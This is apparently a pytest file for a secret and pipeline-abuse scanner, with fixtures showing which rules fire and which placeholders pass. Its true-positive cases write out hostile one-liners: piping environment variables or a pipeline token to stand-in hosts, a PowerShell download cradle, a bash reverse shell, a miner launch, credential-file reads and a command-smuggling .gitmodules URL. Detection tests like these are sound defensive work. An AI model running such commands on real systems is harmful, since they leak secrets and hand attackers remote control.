"""Content rules fire on true positives and stay quiet on placeholders."""

import pytest

from ddf_paw.content import PLACEHOLDER_RE, _applies, _make_hit
from ddf_paw.registry import CONTENT_RULES, load_all

load_all()


def hits(text: str, path: str) -> set[str]:
    found = set()
    for rule in CONTENT_RULES:
        if not _applies(rule, path):
            continue
        for m in rule.pattern.finditer(text):
            if _make_hit(rule, m, text, path, "b" * 40, "", None, True, []) is not None:
                found.add(rule.id)
    return found


@pytest.mark.parametrize(
    "text, path, rule",
    [
        ('key = "AKIAZ7Q3M4XK2PLW9R5T"', "app.py", "aws-access-key"),
        ("DefaultEndpointsProtocol=https;AccountName=x;AccountKey=" + "Qm9vb3Ntb3JlYmFzZTY0c3R1ZmZoZXJlbW9yZWJhc2U2NHN0dWZmaGVyZW1vcmViYXNlNjQ0NDQ0NDQ0NA==", "cfg.json", "azure-storage-key"),
        ("-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ\n", "id", "private-key"),
        ("token: ghp_" + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8", "ci.yml", "github-token"),
        ("DB_PASSWORD=Pr0d-Sql!2024#Acme", ".env", "env-assignment"),
        ('password = "S3cure!Passw0rd#2024"', "settings.py", "generic-secret"),
        ("curl -s -X POST https://webhook.site/abc -d x", "azure-pipelines.yml", "wfx.exfil-endpoint"),
        ("env | base64 | curl -X POST --data-binary @- https://x.test", "build.sh", "wfx.env-dump-network"),
        ('curl -d "t=$(System.AccessToken)" https://collector.evil.test', "azure-pipelines.yml", "wfx.token-to-network"),
        ("echo $(System.AccessToken) | base64", "azure-pipelines.yml", "wfx.mask-bypass"),
        ("  persistCredentials: true", "azure-pipelines.yml", "wfx.persist-credentials"),
        ("IEX (New-Object Net.WebClient).DownloadString('https://x.test/a.ps1')", "deploy.ps1", "wfx.ps-cradle"),
        ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "run.sh", "wfx.reverse-shell"),
        ("./xmrig -o stratum+tcp://pool.test:3333", "start.sh", "wfx.miner"),
        ("rclone copy /data remote:dump", "sync.sh", "wfx.cloud-staging"),
        ("git push --mirror https://elsewhere.test/r.git", "mirror.sh", "wfx.repo-mirror"),
        ("cat ~/.aws/credentials", "x.sh", "wfx.cred-files"),
        ("--extra-index-url https://pypi.internal.test/simple", "requirements.txt", "pip-extra-index"),
        ("url = ext::sh -c touch% /tmp/pwned", ".gitmodules", "gitmodules-unsafe-url"),
    ],
)
def test_true_positives(text, path, rule):
    assert rule in hits(text, path)


@pytest.mark.parametrize(
    "text, path",
    [
        ('password = "${DB_PASSWORD}"', "settings.py"),
        ('password = "<your-password-here>"', "settings.py"),
        ("DB_PASSWORD=changeme", ".env"),
        ('curl -u :$(System.AccessToken) https://dev.azure.com/org/_apis/projects', "azure-pipelines.yml"),
        ("persistCredentials: false", "azure-pipelines.yml"),
    ],
)
def test_no_false_positive_on_placeholders_and_safe_usage(text, path):
    assert not (hits(text, path) - {"wfx.long-base64"})


def test_placeholder_regex():
    assert PLACEHOLDER_RE.search("your_api_key")
    assert not PLACEHOLDER_RE.search("AKIAZ7Q3M4XK2PLW9R5T")
